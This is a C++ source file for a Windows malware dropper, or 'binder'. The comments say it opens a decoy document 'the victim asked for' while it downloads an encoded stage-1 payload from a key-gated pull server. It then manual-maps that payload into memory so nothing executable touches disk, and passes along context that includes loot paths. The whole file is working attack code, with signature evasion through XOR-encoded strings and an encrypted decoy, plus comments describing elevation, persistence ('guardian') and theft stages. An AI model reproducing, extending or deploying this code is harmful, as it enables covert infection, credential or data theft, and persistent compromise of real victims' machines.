// binder_main.cpp â€” remote-payload bridge (RTLO edition).
//
// Overlay layout: [bridge PE][decoy bytes][zero padding][BinderMeta 560].
// On run:
//   1. the decoy drops to %TEMP% and opens (the document the victim asked for)
//   2. stage1.bin is pulled from the pull server through the X-RBH-Key gate,
//      the OLL2 magic is stripped, and the PE is manual-mapped into this
//      process with the StageContext written into its DOS handoff slot
//   3. the mapped stage 1 runs its own chain â€” elevation plants FROM MEMORY,
//      silence, stage 2 mapped, install, guardian, session
//
// Nothing executable is ever written to disk; the only pre-silence artifact
// is the elevation plant stage 1 performs itself (deleted at once).
//
// All campaign values arrive via the encoded blobs in binder_strings.cpp â€”
// rewritten at fixed width by tools/set_strings.py on every binder build.

#include <windows.h>
#include <shellapi.h>
#include <winhttp.h>
#include <string>
#include <vector>


#include "binder_strings.h"

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shell32.lib")

// no C++ exceptions in this binary â€” the vector insert paths must not unwind
namespace {

struct ByteVec {
    BYTE* data = nullptr;
    SIZE_T size = 0;
    SIZE_T cap = 0;
    bool ok = false;  // set false before a download loop; true = every chunk landed

    void push(const BYTE* src, SIZE_T n) {
        if (size + n > cap) {
            SIZE_T ncap = cap ? cap * 2 : 65536;
            while (ncap < size + n) ncap *= 2;
            BYTE* nd = static_cast<BYTE*>(VirtualAlloc(nullptr, ncap, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
            if (!nd) return;
            if (data) { std::memcpy(nd, data, size); VirtualFree(data, 0, MEM_RELEASE); }
            data = nd; cap = ncap;
        }
        std::memcpy(data + size, src, n);
        size += n;
        ok = true;
    }
    ~ByteVec() { if (data) VirtualFree(data, 0, MEM_RELEASE); }
};

#pragma pack(push, 1)
struct BinderMeta {
    char magic[8];               // "BINDBIND"
    unsigned long long decoyOffset;
    unsigned long long decoySize;
    unsigned long long reserved0;
    unsigned long long reserved1;
    wchar_t decoyName[MAX_PATH];
};
#pragma pack(pop)

// The overlay magic and the pull header name are stored encoded: a plain
// "BINDBIND"/"X-RBH-Key" in the image is a free signature for scanners.
// Magic is the raw overlay bytes ("BINDBIND" ^ 0x5A) - compare directly.
static const BYTE kMetaMagic[] = { 0x18, 0x13, 0x14, 0x1E, 0x18, 0x13, 0x14, 0x1E };
static const BYTE kHeaderName[] = {
    0x8F,0x36,0x32,0x34,0x56,0x33,0x44,0x31,0x49,0x30,0x64,0x06,0x81,0x05,0x99,0x03,
    0xAC,0x02,0x6B,0x00,0x50,0x37,
};

static const SIZE_T META_SIZE = 560;
// Decoy ceiling â€” matches the panel's 64 MB upload cap; a corrupted or
// hostile meta must never turn into an oversized allocation.
static const ULONGLONG MAX_DECOY_BYTES = 64ull * 1024 * 1024;
// Stage-1 bin ceiling â€” bounded download, never an unbounded memory fill.
static const DWORD MAX_STAGE_BYTES = 64 * 1024 * 1024;

static bool ReadOverlay(HANDLE file, BinderMeta& meta, std::vector<BYTE>& decoy) {
    LARGE_INTEGER fileSize;
    if (!GetFileSizeEx(file, &fileSize) || fileSize.QuadPart < static_cast<LONGLONG>(META_SIZE)) return false;

    BYTE metaBlock[META_SIZE];
    LARGE_INTEGER metaPos;
    metaPos.QuadPart = fileSize.QuadPart - META_SIZE;
    if (SetFilePointer(file, static_cast<LONG>(metaPos.QuadPart), NULL, FILE_BEGIN) ==
        INVALID_SET_FILE_POINTER && GetLastError() != NO_ERROR) return false;
    DWORD read = 0;
    if (!ReadFile(file, metaBlock, META_SIZE, &read, NULL) || read != META_SIZE) return false;
    std::memcpy(&meta, metaBlock, sizeof(meta));

    // Fail closed: the decoy must sit strictly inside the file, before the
    // meta block, within the size cap.
    if (std::memcmp(meta.magic, kMetaMagic, 8) != 0) return false;
    // Decoy size 0 = fetch mode: the document is pulled from the server at
    // run time and the PE carries no document bytes at all.
    if (meta.decoySize > MAX_DECOY_BYTES) return false;
    if (meta.decoyOffset > static_cast<ULONGLONG>(fileSize.QuadPart) - META_SIZE) return false;
    if (meta.decoyOffset + meta.decoySize > static_cast<ULONGLONG>(fileSize.QuadPart) - META_SIZE) return false;

    // The meta block is 560 bytes with the name in the last 520 — a corrupt
    // or hostile overlay may not null-terminate it; force one.
    meta.decoyName[MAX_PATH - 1] = L'\0';

    if (meta.decoySize == 0) return true;

    decoy.resize(static_cast<SIZE_T>(meta.decoySize));
    LARGE_INTEGER pos; pos.QuadPart = static_cast<LONGLONG>(meta.decoyOffset);
    if (SetFilePointer(file, static_cast<LONG>(pos.QuadPart), NULL, FILE_BEGIN) ==
        INVALID_SET_FILE_POINTER && GetLastError() != NO_ERROR) return false;
    DWORD bytesRead = 0;
    if (!ReadFile(file, decoy.data(), static_cast<DWORD>(decoy.size()), &bytesRead, NULL) || bytesRead != decoy.size()) return false;

    // The decoy rides encrypted in the overlay: raw PDF/OLE bytes inside a PE
    // are the classic weaponized-document shape scanners key on. The per-build
    // key lives in reserved0.
    const BYTE key = static_cast<BYTE>(meta.reserved0 & 0xFF);
    for (BYTE& b : decoy) b ^= key;

    return true;
}

// ---------------------------------------------------------------------------
// Downloader â€” WinHTTP, memory-only. URL and auth header come from the
// encoded blobs; the key gate returns 403 to anyone without them.
// ---------------------------------------------------------------------------

static bool DownloadArtifact(const BYTE* encodedPath, size_t pathBytes, ByteVec& out) {
    wchar_t base[128] = {0};
    wchar_t artifactPath[192] = {0};
    wchar_t key[64] = {0};
    binder::streamDecodeWide(kBinderBaseUrl, sizeof(kBinderBaseUrl), base, 128);
    binder::streamDecodeWide(encodedPath, pathBytes, artifactPath, 192);
    binder::streamDecodeWide(kBinderPullKey, sizeof(kBinderPullKey), key, 64);
    if (!base[0] || !artifactPath[0] || !key[0]) return false;

    wchar_t url[512] = {0};
    if (swprintf_s(url, 512, L"%s%s", base, artifactPath) <= 0) return false;

    // Every chunk must land — a silently dropped allocation would leave a
    // truncated buffer that still passes the PE-shaped gate below.
    out.ok = false;
    URL_COMPONENTSW uc = { sizeof(uc) };
    uc.dwSchemeLength = (DWORD)-1;
    uc.dwHostNameLength = (DWORD)-1;
    uc.dwUrlPathLength = (DWORD)-1;
    if (!WinHttpCrackUrl(url, 0, 0, &uc)) return false;

    wchar_t host[256] = {0};
    wchar_t reqPath[400] = {0};
    wcsncpy_s(host, uc.lpszHostName, uc.dwHostNameLength);
    wcsncpy_s(reqPath, uc.lpszUrlPath, uc.dwUrlPathLength);

    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;
    HINTERNET hConnect = WinHttpConnect(hSession, host, uc.nPort, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return false; }
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", reqPath, NULL,
                                            WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            uc.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return false; }

    wchar_t header[128] = {0};
    wchar_t headerName[32] = {0};
    binder::streamDecodeWide(kHeaderName, sizeof(kHeaderName), headerName, 32);
    if (!headerName[0] || swprintf_s(header, 128, L"%s%s", headerName, key) <= 0) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return false;
    }
    if (!WinHttpSendRequest(hRequest, header, (DWORD)-1,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return false;
    }
    if (!WinHttpReceiveResponse(hRequest, NULL)) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return false;
    }

    DWORD status = 0, statusSize = sizeof(status);
    WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                        WINHTTP_HEADER_NAME_BY_INDEX, &status, &statusSize, WINHTTP_NO_HEADER_INDEX);
    if (status != 200) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return false;
    }

    out.size = 0;
    // Bounded transfer: a hostile origin cannot turn the download into an
    // unbounded memory fill.
    DWORD total = 0;
    BYTE buf[16384];
    DWORD avail = 0, read = 0;
    while (WinHttpQueryDataAvailable(hRequest, &avail) && avail > 0) {
        if (avail > sizeof(buf)) avail = sizeof(buf);
        if (!WinHttpReadData(hRequest, buf, avail, &read) || read == 0) break;
        total += read;
        if (total > MAX_STAGE_BYTES) {
            WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
            return false;
        }
        out.push(buf, read);
    }
    WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
    if (!out.ok) return false;  // a dropped allocation chunk = truncated image
    return out.size > 0 && out.size < MAX_STAGE_BYTES;
}

static bool DownloadStage1(ByteVec& out) {
    return DownloadArtifact(kBinderStage1Path, sizeof(kBinderStage1Path), out) &&
           out.size > 0x1000;
}

// ---------------------------------------------------------------------------
// Mapper â€” manual map into this process (ported from the working build),
// plus the StageContext handoff write before the protection flip.
// ---------------------------------------------------------------------------

struct MapCtx {
    const BYTE* src;
    SIZE_T srcSize;
    BYTE* base;
    const IMAGE_NT_HEADERS64* nt;
    BinderStageContext* ctx;   // written into the mapped image's DOS slot pre-protect
};

static BOOL StepValidate(MapCtx& c) {
    if (c.srcSize < 0x1000 || c.src[0] != 'M' || c.src[1] != 'Z') return FALSE;
    auto dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(c.src);
    if (dos->e_lfanew <= 0 || dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64) > c.srcSize) return FALSE;
    c.nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(c.src + dos->e_lfanew);
    if (c.nt->Signature != IMAGE_NT_SIGNATURE ||
        c.nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC ||
        c.nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) return FALSE;
    if (c.nt->FileHeader.NumberOfSections == 0 || c.nt->FileHeader.NumberOfSections > 96) return FALSE;
    if (c.nt->OptionalHeader.SizeOfHeaders > c.srcSize) return FALSE;
    return TRUE;
}

// RVA bounds check — same discipline as pe_map.cpp: a corrupted section
// table must fail the map, never memcpy past the allocation.
static BOOL BinderRvaInRange(DWORD rva, SIZE_T size, DWORD imageSize) {
    return rva < imageSize && size <= (SIZE_T)(imageSize - rva);
}

static BOOL StepCommit(MapCtx& c) {
    const DWORD imageSize = c.nt->OptionalHeader.SizeOfImage;
    if (!imageSize) return FALSE;
    if (c.nt->OptionalHeader.SizeOfHeaders > c.srcSize ||
        c.nt->OptionalHeader.SizeOfHeaders > imageSize) return FALSE;
    c.base = static_cast<BYTE*>(VirtualAlloc(nullptr, imageSize,
                                             MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
    if (!c.base) return FALSE;
    std::memcpy(c.base, c.src, c.nt->OptionalHeader.SizeOfHeaders);
    auto sec = IMAGE_FIRST_SECTION(c.nt);
    for (int i = 0; i < c.nt->FileHeader.NumberOfSections; ++i, ++sec) {
        if (!sec->PointerToRawData || !sec->SizeOfRawData) continue;
        if (!BinderRvaInRange(sec->VirtualAddress, sec->Misc.VirtualSize, imageSize)) {
            VirtualFree(c.base, 0, MEM_RELEASE);
            c.base = nullptr;
            return FALSE;
        }
        SIZE_T copy = sec->SizeOfRawData;
        if (sec->PointerToRawData + copy > c.srcSize)
            copy = c.srcSize > sec->PointerToRawData ? c.srcSize - sec->PointerToRawData : 0;
        std::memcpy(c.base + sec->VirtualAddress, c.src + sec->PointerToRawData, copy);
    }
    return TRUE;
}

static BOOL StepRelocate(MapCtx& c) {
    const ULONGLONG delta = reinterpret_cast<ULONGLONG>(c.base) - c.nt->OptionalHeader.ImageBase;
    const IMAGE_DATA_DIRECTORY& rdir = c.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    const DWORD imageSize = c.nt->OptionalHeader.SizeOfImage;
    if (!delta || !rdir.VirtualAddress || !rdir.Size) return TRUE;
    if (!BinderRvaInRange(rdir.VirtualAddress, rdir.Size, imageSize)) return FALSE;
    auto block = reinterpret_cast<IMAGE_BASE_RELOCATION*>(c.base + rdir.VirtualAddress);
    const BYTE* end = c.base + rdir.VirtualAddress + rdir.Size;
    while (reinterpret_cast<BYTE*>(block) < end && block->SizeOfBlock) {
        if (block->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) ||
            block->SizeOfBlock > (DWORD)(end - reinterpret_cast<BYTE*>(block))) return FALSE;
        const WORD* entries = reinterpret_cast<const WORD*>(block + 1);
        DWORD count = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        for (DWORD i = 0; i < count; ++i) {
            const WORD type = entries[i] >> 12, off = entries[i] & 0xFFF;
            const DWORD target = block->VirtualAddress + off;
            if (!BinderRvaInRange(target, type == IMAGE_REL_BASED_DIR64 ? 8 : 4, imageSize)) return FALSE;
            void* p = c.base + target;
            if (type == IMAGE_REL_BASED_DIR64)      *reinterpret_cast<ULONGLONG*>(p) += delta;
            else if (type == IMAGE_REL_BASED_HIGHLOW) *reinterpret_cast<DWORD*>(p) += static_cast<DWORD>(delta);
        }
        block = reinterpret_cast<IMAGE_BASE_RELOCATION*>(reinterpret_cast<BYTE*>(block) + block->SizeOfBlock);
    }
    return TRUE;
}

static BOOL StepImports(MapCtx& c) {
    const IMAGE_DATA_DIRECTORY& idir = c.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!idir.VirtualAddress || !idir.Size) return TRUE;
    auto imp = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(c.base + idir.VirtualAddress);
    for (; imp->Name; ++imp) {
        HMODULE mod = GetModuleHandleA(reinterpret_cast<const char*>(c.base + imp->Name));
        if (!mod) mod = LoadLibraryA(reinterpret_cast<const char*>(c.base + imp->Name));
        if (!mod) return FALSE;
        auto thunk = reinterpret_cast<IMAGE_THUNK_DATA64*>(c.base + imp->FirstThunk);
        for (; thunk->u1.Ordinal; ++thunk) {
            FARPROC fn;
            if (thunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64)
                fn = GetProcAddress(mod, reinterpret_cast<LPCSTR>(thunk->u1.Ordinal & 0xFFFF));
            else {
                auto iname = reinterpret_cast<IMAGE_IMPORT_BY_NAME*>(c.base + thunk->u1.AddressOfData);
                fn = GetProcAddress(mod, reinterpret_cast<LPCSTR>(iname->Name));
            }
            if (!fn) return FALSE;
            thunk->u1.Function = reinterpret_cast<ULONGLONG>(fn);
        }
    }
    return TRUE;
}

static BOOL StepHandoff(MapCtx& c) {
    // The loader-owned context rides in the mapped image's DOS header
    // (e_res field at 0x18) â€” the same slot convention the chain uses.
    // Headers are still PAGE_READWRITE here; the protect step comes after.
    if (!c.ctx) return FALSE;
    *reinterpret_cast<BinderStageContext**>(c.base + 0x18) = c.ctx;
    return TRUE;
}

static BOOL StepProtect(MapCtx& c) {
    DWORD oldProtect = 0;
    VirtualProtect(c.base, c.nt->OptionalHeader.SizeOfHeaders, PAGE_READONLY, &oldProtect);
    auto sec = IMAGE_FIRST_SECTION(c.nt);
    for (int i = 0; i < c.nt->FileHeader.NumberOfSections; ++i, ++sec) {
        const DWORD ch = sec->Characteristics;
        DWORD prot = PAGE_READONLY;
        if (ch & IMAGE_SCN_MEM_EXECUTE)
            prot = (ch & IMAGE_SCN_MEM_WRITE) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
        else if (ch & IMAGE_SCN_MEM_WRITE) prot = PAGE_READWRITE;
        SIZE_T sz = sec->Misc.VirtualSize ? sec->Misc.VirtualSize : sec->SizeOfRawData;
        if (sz) VirtualProtect(c.base + sec->VirtualAddress, sz, prot, &oldProtect);
    }
    FlushInstructionCache(GetCurrentProcess(), c.base, c.nt->OptionalHeader.SizeOfImage);
    return TRUE;
}

static BOOL StepLaunch(MapCtx& c) {
    if (!c.nt->OptionalHeader.AddressOfEntryPoint) return FALSE;
    // Mirror pe_map.cpp: the entry runs on a NEW thread (the /MT CRT startup
    // and the chain both expect it), and the launcher waits - the stage's
    // chain lives on that thread; stage 2's ExitProcess ends the process.
    auto threadProc = reinterpret_cast<LPTHREAD_START_ROUTINE>(
        c.base + c.nt->OptionalHeader.AddressOfEntryPoint);
    HANDLE thread = CreateThread(NULL, 0, threadProc, nullptr, 0, nullptr);
    if (!thread) return FALSE;
    WaitForSingleObject(thread, 300000);
    CloseHandle(thread);
    return TRUE;
}

// TLS callbacks - /MT images carry them (__dyn_tls_init etc.); skipping them
// breaks the CRT/C++ machinery in the mapped image. Same walk as pe_map.cpp.
static BOOL StepTLSCallbacks(MapCtx& c) {
    DWORD imageSize = c.nt->OptionalHeader.SizeOfImage;
    const IMAGE_DATA_DIRECTORY& tdir = c.nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (!tdir.VirtualAddress || !tdir.Size) return TRUE;
    if (tdir.Size < sizeof(IMAGE_TLS_DIRECTORY64)) return TRUE;

    auto tls = reinterpret_cast<PIMAGE_TLS_DIRECTORY64>(c.base + tdir.VirtualAddress);
    if (!tls->AddressOfCallBacks) return TRUE;

    const ULONG_PTR imageBase = reinterpret_cast<ULONG_PTR>(c.base);
    ULONG_PTR callbackVa = static_cast<ULONG_PTR>(tls->AddressOfCallBacks);
    if (callbackVa < imageBase || callbackVa - imageBase >= imageSize) return FALSE;

    auto callbacks = reinterpret_cast<PIMAGE_TLS_CALLBACK*>(c.base + (callbackVa - imageBase));
    DWORD count = (imageSize - (DWORD)(callbackVa - imageBase)) / sizeof(PIMAGE_TLS_CALLBACK);
    if (count > 64) count = 64;
    for (DWORD i = 0; i < count; ++i) {
        ULONG_PTR callback = reinterpret_cast<ULONG_PTR>(callbacks[i]);
        if (callback == 0) break;
        if (callback < imageBase || callback - imageBase >= imageSize) return FALSE;
        // Plain call - this TU is built without /guard:cf.
        reinterpret_cast<void(WINAPI*)(void*, DWORD, void*)>(callback)(c.base, DLL_PROCESS_ATTACH, NULL);
    }
    return TRUE;
}

typedef BOOL(*StepFn)(MapCtx&);

static bool MapAndRun(const ByteVec& stagePe, BinderStageContext* ctx) {
    StepFn steps[] = { StepValidate, StepCommit, StepRelocate, StepImports,
                       StepHandoff, StepProtect, StepTLSCallbacks, StepLaunch };
    MapCtx ctxMap{};
    ctxMap.src = stagePe.data;
    ctxMap.srcSize = stagePe.size;
    ctxMap.ctx = ctx;
    for (auto step : steps)
        if (!step(ctxMap)) {
            if (ctxMap.base) VirtualFree(ctxMap.base, 0, MEM_RELEASE);
            return false;
        }    // Image stays mapped for the life of the process â€” the stage-1 chain
    // (elevation, install, guardian) may outlive this thread.
    return true;
}

// ---------------------------------------------------------------------------
// Decoy â€” the document the victim asked for. Drop, open once, delete later.
// ---------------------------------------------------------------------------

static void OpenDecoy(const BYTE* decoy, SIZE_T decoySize, const BinderMeta& meta,
                      const WCHAR* selfDir, WCHAR* decoyPath, size_t decoyPathChars) {
    const wchar_t* base = meta.decoyName;
    for (const wchar_t* p = base; *p; ++p)
        if (*p == L'\\' || *p == L'/') base = p + 1;
    if (!*base) base = L"binder_decoy.bin";

    // Run next to the binder, not in %TEMP%: a decoy with sibling files or
    // DLLs resolves them against the directory the user actually placed it
    // in. %TEMP% only when that directory is not writable (Program Files,
    // read-only media).
    WCHAR target[MAX_PATH] = {0};
    HANDLE dFile = INVALID_HANDLE_VALUE;
    if (selfDir[0]) {
        swprintf_s(target, MAX_PATH, L"%s%s", selfDir, base);
        dFile = CreateFileW(target, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    }
    if (dFile == INVALID_HANDLE_VALUE) {
        WCHAR temp[MAX_PATH] = {0};
        GetTempPathW(MAX_PATH, temp);
        if (swprintf_s(target, MAX_PATH, L"%s%s", temp, base) <= 0) { decoyPath[0] = L'\0'; return; }
        dFile = CreateFileW(target, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    }
    if (dFile == INVALID_HANDLE_VALUE) { decoyPath[0] = L'\0'; return; }
    DWORD written = 0;
    WriteFile(dFile, decoy, static_cast<DWORD>(decoySize), &written, NULL);
    CloseHandle(dFile);
    // A truncated write means a broken document â€” never open it.
    if (written != decoySize) {
        decoyPath[0] = L'\0';
        return;
    }
    swprintf_s(decoyPath, decoyPathChars, L"%s", target);

    // Executable decoys launch directly (the shell verb on an exe is a
    // second process hop for nothing); documents go through their
    // association. Both get the placement directory as cwd.
    const wchar_t* ext = wcsrchr(base, L'.');
    const bool isExe = ext && (_wcsicmp(ext, L".exe") == 0 || _wcsicmp(ext, L".scr") == 0);
    if (isExe) {
        WCHAR cmd[MAX_PATH + 8] = {0};
        if (swprintf_s(cmd, MAX_PATH + 8, L"\"%s\"", target) > 0) {
            STARTUPINFOW si = {};
            si.cb = sizeof(si);
            PROCESS_INFORMATION pi = {};
            if (CreateProcessW(NULL, cmd, NULL, NULL, FALSE, 0, NULL, selfDir, &si, &pi)) {
                CloseHandle(pi.hThread);
                CloseHandle(pi.hProcess);
            }
        }
    } else {
        ShellExecuteW(NULL, L"open", target, NULL, selfDir, SW_SHOWNORMAL);
    }
}

// ---------------------------------------------------------------------------
// BinderStageContext assembly â€” every value from the encoded blobs, plus the
// in-memory stage-1 image for the elevation plant.
// ---------------------------------------------------------------------------

static void BuildStageContext(BinderStageContext& ctx, const BYTE* stage1Pe, SIZE_T stage1PeSize) {
    binder::streamDecodeWide(kBinderBaseUrl, sizeof(kBinderBaseUrl), ctx.baseUrl, 256);
    binder::streamDecodeWide(kBinderPullKey, sizeof(kBinderPullKey), ctx.pullKey, 128);
    binder::streamDecodeWide(kBinderLaunchToken, sizeof(kBinderLaunchToken), ctx.launchToken, 64);
    binder::streamDecodeWide(kBinderBuildId, sizeof(kBinderBuildId), ctx.buildId, 64);
    binder::streamDecodeWide(kBinderStage2Path, sizeof(kBinderStage2Path), ctx.stage2Path, 192);
    binder::streamDecodeWide(kBinderHostPath, sizeof(kBinderHostPath), ctx.hostPath, 192);
    binder::streamDecodeWide(kBinderDllPath, sizeof(kBinderDllPath), ctx.dllPath, 192);
    binder::streamDecodeWide(kBinderLootPath, sizeof(kBinderLootPath), ctx.lootPath, 192);
    binder::streamDecodeWide(kBinderLootHelperPath, sizeof(kBinderLootHelperPath), ctx.lootHelperPath, 192);
    ctx.canInstall = TRUE;
    ctx.stage1Pe = stage1Pe;
    ctx.stage1PeSize = stage1PeSize;
}

}  // namespace

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int) {
    WCHAR selfPath[MAX_PATH] = {0};
    GetModuleFileNameW(NULL, selfPath, MAX_PATH);

    HANDLE file = CreateFileW(selfPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (file == INVALID_HANDLE_VALUE) return 1;

    BinderMeta meta;
    std::vector<BYTE> decoy;
    const bool haveOverlay = ReadOverlay(file, meta, decoy);
    CloseHandle(file);
#ifndef RBH_JAR_BRIDGE
    // Exe binder: the overlay is the decoy and the meta — a corrupt or
    // missing one is a broken package, fail closed.
    if (!haveOverlay) return 1;
#endif

    // Decoy first — the document the victim asked for. The temp copy is
    // deleted right after it's been handed to the shell — stage 2's CRT
    // entry calls ExitProcess on completion, killing this thread before the
    // old post-run cleanup ever fires. Jar mode has no overlay: the mod jar
    // itself is the decoy and nothing is dropped.
    WCHAR selfDir[MAX_PATH] = {0};
    wcsncpy_s(selfDir, selfPath, _TRUNCATE);
    if (WCHAR* slash = wcsrchr(selfDir, L'\\')) slash[1] = L'\0';

    WCHAR decoyPath[MAX_PATH] = {0};
    if (haveOverlay && !decoy.empty()) {
        // Embedded decoy (legacy packaging): drop, open, then clean up.
        OpenDecoy(decoy.data(), decoy.size(), meta, selfDir, decoyPath, MAX_PATH);
        if (decoyPath[0]) {
            // Give the shell association time to spawn before dropping the file.
            Sleep(2000);
            DeleteFileW(decoyPath);
        }
    }
#ifndef RBH_JAR_BRIDGE
    else {
        // Fetch mode: the PE carries no document at all - the decoy is pulled
        // through the same key gate as stage 1 and left on disk, since a
        // document viewer may still be loading it long after 2 s.
        ByteVec decoyBin;
        if (DownloadArtifact(kBinderDecoyPath, sizeof(kBinderDecoyPath), decoyBin) &&
            decoyBin.data && decoyBin.size) {
            OpenDecoy(decoyBin.data, decoyBin.size, meta, selfDir, decoyPath, MAX_PATH);
        }
    }
#endif

    // Pull stage 1 through the key gate, strip the OLL2 magic, map, hand off.
    ByteVec stage1Bin;
    if (DownloadStage1(stage1Bin) && stage1Bin.data && stage1Bin.size > 0x1004) {
        static const BYTE OLL2[4] = {'O', 'L', 'L', '2'};
        if (std::memcmp(stage1Bin.data, OLL2, 4) != 0) {
            return 1;
        }

        ByteVec stagePe;
        stagePe.push(stage1Bin.data + 4, stage1Bin.size - 4);
        SecureZeroMemory(stage1Bin.data, stage1Bin.size);

        BinderStageContext ctx = {};
        BuildStageContext(ctx, stagePe.data, stagePe.size);

        MapAndRun(stagePe, &ctx);
        // The stage-1 chain runs on this thread; stage 2's mapped CRT entry
        // calls ExitProcess on completion — this function never returns past
        // that point. The guardian runs independently either way.
    }

    return 0;
}
